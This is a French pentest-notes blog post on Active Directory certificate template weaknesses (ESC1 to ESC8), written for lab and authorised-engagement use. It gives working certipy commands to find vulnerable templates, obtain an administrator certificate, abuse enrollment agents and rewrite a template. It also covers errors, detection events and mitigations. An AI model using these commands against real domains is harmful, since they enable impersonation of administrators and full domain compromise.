---
lang: fr
title: "AD CS : trouver les modèles de certificats faibles, et les corriger"
permalink: /posts/ad-cs-finding-and-fixing-weak-templates/
date: 2026-12-27 11:30:00 +0100
categories: [OSCP Notes, Active Directory]
tags: [oscp, active-directory, adcs, certificates]
description: "Les quatre réglages qui font un ESC1, les cas voisins, et pourquoi un certificat survit à un changement de mot de passe."
---

## Quand l'utiliser

Dès qu'un domaine a une autorité de certification, avec n'importe quel compte. Les modèles sont souvent copiés une fois, ajustés jusqu'à ce que ça marche, puis oubliés.

## Commandes rapides

```bash
certipy find -u user@corp.local -p 'password' -dc-ip 10.10.10.10 -vulnerable -stdout
certipy find -u user@corp.local -p 'password' -dc-ip 10.10.10.10 -enabled -text
```

La première commande montre ce que votre compte peut utiliser. La seconde liste tous les modèles activés, utile pour lire un réglage que l'outil ne signale pas.

## Comment ça marche

Un certificat peut servir à se connecter au domaine, comme un mot de passe. Un modèle dit qui peut en demander un, pour quel usage, et qui choisit le nom inscrit dedans.

### ESC1 : quatre réglages en même temps

| Réglage | Pourquoi il compte |
|---|---|
| votre groupe peut s'inscrire | vous pouvez faire la demande |
| l'usage permet l'authentification | le certificat ouvre une session |
| le **demandeur fournit le sujet** | vous choisissez le nom |
| ni approbation, ni signature exigée | personne ne vérifie |

S'il en manque un, ce n'est pas un ESC1. Avec les quatre, demandez un certificat au nom d'un administrateur, puis utilisez-le :

```bash
certipy account -u user@corp.local -p 'password' -dc-ip 10.10.10.10 -user administrator read
certipy req -u user@corp.local -p 'password' -dc-ip 10.10.10.10 \
  -target ca01.corp.local -ca CORP-CA -template WebUser \
  -upn administrator@corp.local -sid S-1-5-21-<DOMAIN>-500
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.10
```

La valeur de `-sid` compte : depuis les mises à jour de mai 2022, les contrôleurs comparent l'identifiant du compte à celui du certificat, et refusent un certificat qui ne l'a pas quand cette vérification est imposée.

### Les cas voisins

| Cas | Faiblesse |
|---|---|
| ESC2, ESC3 | le certificat permet des demandes **au nom de** quelqu'un d'autre |
| ESC4 | vous pouvez modifier le modèle lui-même |
| ESC6 | l'autorité accepte un nom alternatif dans n'importe quelle demande |
| ESC7 | vous avez des droits d'administration sur l'autorité |
| ESC8 | l'inscription web accepte une [authentification relayée](/posts/ntlm-relay-who-can-be-relayed-where/) |

ESC3 en deux demandes :

```bash
certipy req -u user@corp.local -p 'password' -dc-ip 10.10.10.10 -target ca01.corp.local -ca CORP-CA -template Agent
certipy req -u user@corp.local -p 'password' -dc-ip 10.10.10.10 -target ca01.corp.local -ca CORP-CA -template User \
  -pfx user.pfx -on-behalf-of 'CORP\administrator'
```

ESC4 : sauvegardez le modèle, changez-le, utilisez-le comme dans ESC1, puis restaurez-le aussitôt. Entre-temps, **tout le domaine** est exposé : à faire en lab, ou en mission avec un accord écrit.

```bash
certipy template -u user@corp.local -p 'password' -dc-ip 10.10.10.10 -template WebUser -save-configuration webuser.json
certipy template -u user@corp.local -p 'password' -dc-ip 10.10.10.10 -template WebUser -write-default-configuration
certipy template -u user@corp.local -p 'password' -dc-ip 10.10.10.10 -template WebUser -write-configuration webuser.json -no-save
```

## Erreurs fréquentes

- **Se fier à un modèle non publié.** Il doit être activé sur une autorité pour servir.
- **`KDC_ERR_PADATA_TYPE_NOSUPP`.** Le contrôleur n'accepte pas les certificats en Kerberos. Certipy peut essayer LDAPS à la place : `-ldap-shell`.
- **`KDC_ERR_CERTIFICATE_MISMATCH`.** L'identifiant manque ou est faux : vérifiez `-sid`.
- **Changer le mot de passe de la victime et croire que c'est fini.** Le certificat reste valable jusqu'à son expiration ou sa révocation.
- **Garder des fichiers `.pfx`.** Ils valent un mot de passe. Chiffrez-les, puis supprimez-les à la fin.

## Détection et atténuation

- Retirer « fourni dans la demande » des modèles qui permettent l'authentification. À défaut, exiger l'approbation d'un responsable.
- Réserver l'inscription aux groupes qui en ont besoin, et vérifier qui peut modifier les modèles et l'autorité.
- Protéger l'autorité comme un contrôleur de domaine : sa clé peut signer n'importe quelle identité.
- Activer l'audit sur l'autorité, et suivre les événements 4886 et 4887 (demande, émission), ainsi que 4768 avec un certificat pour un compte privilégié.
- En cas d'incident, révoquer les certificats en plus de changer les mots de passe.

## Références

- [Certipy : élévation de privilèges](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation)
- [Certified Pre-Owned (SpecterOps)](https://posts.specterops.io/certified-pre-owned-d95910965cd2)
- [KB5014754 : authentification par certificat (Microsoft)](https://support.microsoft.com/topic/ad2c23b0-15d8-4340-a468-4d4f3b188f16)
- [MITRE ATT&CK T1649 : Steal or Forge Authentication Certificates](https://attack.mitre.org/techniques/T1649/)
